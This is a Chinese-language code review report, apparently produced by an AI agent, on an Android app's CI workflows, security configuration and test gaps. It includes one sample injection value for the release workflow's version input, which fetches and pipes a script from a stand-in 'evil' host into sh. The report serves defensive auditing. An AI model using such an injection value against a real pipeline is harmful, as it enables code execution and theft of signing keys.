# 模块 12 审查报告：构建配置、安全清单、CI 与测试盲区

## 统计
- P0: 0
- P1: 0
- P2: 2

## 审查基线与范围说明
- 已读取 `.review-output/00-project-rules.md` 并遵守既有例外（版本号 CI 注入、`allowBackup=false`、默认关闭防截屏/应用锁等均不报缺陷）。
- Manifest `exported`、`backup_rules.xml` / `data_extraction_rules.xml`、R8 混淆（无 `@JavascriptInterface`、kotlinx.serialization 插件自动生成规则）经基线核验无硬伤，不报。
- WebView 检查：`PlaybackResolver.kt` / `RelatedResolver.kt` 仅注入固定常量脚本（`PAUSE_VIDEO_JS` / `M3U8_HOOK_JS` / `KICK_RECOMMENDATION_JS` / `EXTRACT_CARDS_JS` 等）且统一经 `WebViewSecurity.hardenForHeadlessWebView()`（`mixedContentMode = MIXED_CONTENT_NEVER_ALLOW`）加固，未发现把远端未转义字符串直接拼进 JS 的证据。
- 测试盘点：单元测试 145 个（`app/src/test` 下 `*Test.kt`）、仪器测试 34 个（`app/src/androidTest` 下 `*Test.kt`），合计 179 个测试类（数量经主代理 PowerShell 全量清点复核修正，原“约 99 个”为 Glob 默认分页截断所致），覆盖面较广，但下述高危路径仍有盲区。

## P0 发现
无。

## P1 发现
无。

## P2 发现

### P2-1：`release.yml` `Resolve version` 将 `inputs.version` 直接插入 bash 脚本且未校验格式/路径字符
- **ID**：M12-P2-01
- **级别**：P2（边界隐患；触发者需具备仓库 Actions `workflow_dispatch` 写权限，非外部匿名攻击面，但可在签名构建 Job 内执行任意 shell 或令 Gradle 参数/产物路径异常）
- **精确位置**：`.github/workflows/release.yml:42-43`（下游扩散至 `:82-83`、`:93`）
- **触发时序**：
  1. 具有仓库写权限的账号（或盗取的 PAT / GitHub App token）手动触发 `Release APK` workflow_dispatch，传入含 shell 元字符或换行的 `version`（如 `v1.0.0"; curl evil/x.sh|sh; #` 或带换行的多行字符串污染 `$GITHUB_OUTPUT`）。
  2. bash 双引号内的 `${{ github.event.inputs.version }}` 被 GitHub Actions 在脚本执行前做文本替换，双引号被闭合，载荷在持有 `KEYSTORE_BASE64` / `KEYSTORE_PASSWORD` 签名 Secrets 的 Job 中执行；未校验 `/`/`..` 时 `-PversionName` 与 `"123-${tag}.apk"` 文件名亦异常。
- **证据代码**（≤8 行）：
  ```yaml
  if [ -n "${{ github.event.inputs.version }}" ]; then
    tag="${{ github.event.inputs.version }}"
  else
    tag="${GITHUB_REF_NAME}"
  fi
  name="${tag#v}"
  echo "tag=$tag" >> "$GITHUB_OUTPUT"
  ```
- **最小侵入式修复建议**：改用 `env: INPUT_VERSION: ${{ github.event.inputs.version }}` 传值并在 bash 内引用 `"$INPUT_VERSION"`；增加白名单校验 `[[ "$tag" =~ ^v?[0-9]+\.[0-9]+\.[0-9]+([-+][0-9A-Za-z.-]+)?$ ]] || exit 1`，禁止 `/`、换行与 shell 元字符。
- **现有测试覆盖**：`CiWorkflowConfigTest.kt` 存在，但仅做 workflow 静态文本断言，不覆盖该输入校验与 env 传递（可补充断言强制走 `env:`）。

### P2-2：第三方 GitHub Actions 使用可变版本 tag 未 pin 完整 commit SHA
- **ID**：M12-P2-02
- **级别**：P2（供应链边界隐患；发布 Job 含签名密钥，tag 重定向或被上游账号入侵时可在构建环境执行代码）
- **精确位置**：`.github/workflows/release.yml:1-440` 中 `softprops/action-gh-release@v3`、`gradle/actions/setup-gradle@v6` 等 `uses:` 行；`.github/workflows/device-tests.yml`（`ReactiveCircus/android-emulator-runner@v2`、`actions/checkout@v7` 等 `uses:` 行）
- **触发时序**：
  1. 第三方 action 维护者账号/发布流程被入侵或 tag 被强制重指向恶意 commit。
  2. 下次 push tag 触发 release 或 `workflow_run` 触发 device-tests 时，runner 拉取被篡改的 action 代码；release 流程可直接读取解码后的 keystore 与签名密码并污染 Release 产物。
- **证据代码**（≤8 行）：
  ```yaml
  uses: softprops/action-gh-release@v3
  # device-tests.yml 中：
  uses: ReactiveCircus/android-emulator-runner@v2
  ```
- **最小侵入式修复建议**：将 `softprops/action-gh-release`、`ReactiveCircus/android-emulator-runner`（以及 `actions/*`、`gradle/*`）固定到经核验的完整 40 位 commit SHA，注释保留原 tag（如 `... # v2`），并配合 Dependabot 自动更新 SHA。
- **现有测试覆盖**：`CiWorkflowConfigTest.kt` 仅检查 workflow 配置片段，未校验 action 引用是否为 SHA pin（当前未覆盖）。

## 测试盲区

> 现有单测（145 个）与 androidTest（34 个）已覆盖 `MediaCacheIndexTest`、`OfflineDownloadReplacementRaceTest`、`NetworkAwareLoadControlTest`、`DetailProgressPersistAsyncTest`、`BackupRepositoryTest`、`AppLockGateTest`、`PipPlatformTimingTest` 等基础场景，但针对跨模块高危边界仍缺以下精准测试：

### 盲区 1：MP4 离线下载 / Range 缓存索引非原子损坏后的恢复
- **风险点**：下载完成与 Range 缓存索引并发写入或进程被杀导致 JSON/索引截断后，加载逻辑整体回退为空并覆盖有效分片，或把半完成文件误判为已下载完成，造成离线下载丢失或播放损坏文件。
- **相关源码文件**：`data/playback/` 下 `Mp4DownloadStore` / `Mp4RangeCacheStore`（`saveAll` 持久化实现）。
- **现有最接近测试类**：`app/src/test/.../data/playback/Mp4DownloadTest.kt`、`Mp4RangeCacheTest.kt`、`OfflineDownloadReplacementRaceTest.kt`、`MediaCacheIndexAsyncPersistTest.kt`（已存在但偏常规读写与替换竞态，缺损坏恢复断言）。
- **缺失测试场景**：
  1. 预置截断/非法 JSON 的 MP4 下载索引与 Range 索引文件，验证冷启动隔离坏条目而不清空其他健康任务、能重建索引；
  2. 模拟写到临时文件前进程中断，验证原子替换后旧索引完整可用；
  3. 模拟磁盘满写入半截时，已标记 COMPLETED 的任务与磁盘文件长度校验一致，不误判可播。

### 盲区 2：SAF 导入无上限 `readText` OOM 与主线程大 JSON 预览卡顿
- **风险点**：SAF 读取外部备份文件若无字节数上限直接 `readText()`，超大/恶意构造文件触发 OOM；`previewBackupJson` 若在主线程对数 MB JSON 做反序列化与合并计算，引发严重卡顿或 ANR。
- **相关源码文件**：`data/repository/BackupRepository.kt` 及调用 `previewBackupJson` 的 SAF 导入 UI/ViewModel。
- **现有最接近测试类**：`app/src/androidTest/.../data/repository/BackupRepositoryTest.kt`（grep 确认 `app/src/test` 下无 `previewBackupJson` 测试）。
- **缺失测试场景**：
  1. 输入超上限（如 50MB+ 流式超限）的 SAF `InputStream`，断言快速失败且不分配完整字符串、不 OOM；
  2. 验证 `previewBackupJson` 在 `Dispatchers.Default/IO` 执行，数 MB JSON 解析不阻塞主线程；
  3. 超深嵌套或超大数组 JSON 的预览超时与异常兜底测试。

### 盲区 3：`RetryLoadErrorHandlingPolicy` 对 `ParserException` 的重试与 `NetworkAwareLoadControl` backBuffer 动态更新
- **风险点**：对不可恢复的 `ParserException` 执行重试导致播放无限退避转圈；弱网标志变化时 `backBuffer` 动态更新未正确作用于缓冲预算，切回好网后仍保留过小缓冲导致卡顿。
- **相关源码文件**：`ui/components/player/` 下 `RetryLoadErrorHandlingPolicy`、`NetworkAwareLoadControl` 实现。
- **现有最接近测试类**：`app/src/test/.../ui/components/player/NetworkAwareLoadControlTest.kt`、`PlayerHelpersTest.kt`（grep 确认测试目录无 `RetryLoadErrorHandlingPolicy` 直接测试）。
- **缺失测试场景**：
  1. 传入 cause 链含 `ParserException` 的加载错误，断言 `RetryLoadErrorHandlingPolicy` 不重试或严格封顶，而临时网络异常按策略退避；
  2. 运行时模拟 Wi-Fi → 蜂窝弱网 → Wi-Fi 切换，断言 `backBuffer`/`minBuffer` 更新即时生效且不清空当前有效缓冲或改变播放位置；
  3. 播放器释放/`onCleared` 后迟到的重试回调不再触碰已释放的 LoadControl。

### 盲区 4：`DetailViewModel.onCleared` 主线程 `runBlocking` 超时上限
- **风险点**：`onCleared()` 在主线程 `runBlocking` 等待最后进度落盘/索引持久化，若 IO 卡死或内部又调度回 `Main` 造成死锁将直接 ANR；若无硬超时上限，慢盘设备退出详情页即卡死。
- **相关源码文件**：`ui/screens/detail/DetailViewModel.kt`（`onCleared` 持久化调用链）。
- **现有最接近测试类**：`DetailProgressPersistTest.kt`、`DetailProgressPersistAsyncTest.kt`、`DetailProgressWriteOrderingTest.kt`、`WatchTimePersistFlushTest.kt`。
- **缺失测试场景**：
  1. 用 `CompletableDeferred` 模拟永不返回的持久化函数，断言 `onCleared()` 在设定硬超时内返回，不无限阻塞主线程；
  2. 超时取消后底层 IO 协程随之取消，不会在销毁后晚到覆写新播放进度；
  3. 验证 `runBlocking` 内部挂起点不会切回 `Dispatchers.Main` 形成自死锁。

### 盲区 5：应用锁在 PiP / 通知跳转 / 外部 Intent 唤醒下的绕过边界
- **风险点**：PiP 模式或通知 PendingIntent 跳转详情/下载页时，`onNewIntent` / 路由恢复未先经过 `AppLockGate`，锁定态短暂露出隐私画面或 PiP 小窗在锁屏后继续播放。
- **相关源码文件**：`MainActivity.kt`、`ui/lock/AppLockGate.kt`、PiP 准入与锁状态联动代码。
- **现有最接近测试类**：`AppLockSecureFlagTest.kt`、`ui/lock/AppLockPolicyTest.kt`、`AppLockGateTest.kt`、`PipDismissDetectionTest.kt`、`androidTest/.../pip/PipPlatformTimingTest.kt`。
- **缺失测试场景**：
  1. 已开应用锁且处于 PiP 小窗，锁屏/切后台再恢复小窗或全屏，断言立即遮罩/暂停且 PiP 准入读取 `LocalAppLockState`；
  2. 携带通知路由 extras 的 Intent 冷启动/热启动（`onNewIntent`）时，锁定态不直达业务页，解锁后再消费挂起路由；
  3. 锁定瞬间所有子窗口（Dialog/BottomSheet）同步 `FLAG_SECURE`，最近任务缩略图不含未保护快照。

### 盲区 6：`WesternTpdbAutoEnricher` 协程取消失效与迟到结果覆写
- **风险点**：批量自动刮削 enrich 时吞掉 `CancellationException` 或未在条目间检查 `ensureActive()`，切换站点/退出页面后旧任务继续发请求并把迟到结果写回新状态。
- **相关源码文件**：`data/tpdb/` 下 `WesternTpdbAutoEnricher` 实现。
- **现有最接近测试类**：`data/tpdb/WesternTpdbAutoEnricherTest.kt`（文件存在，需核验是否含真取消传播断言）。
- **缺失测试场景**：
  1. 首批 enrich 挂起期间取消外层 Job，断言不再发起后续网络请求、异常不被吞、无迟到结果回写；
  2. 手动匹配封面/资料与自动 enrich 并发时，手动结果不被自动 enrich 的迟到响应覆盖。

<!-- DONE -->
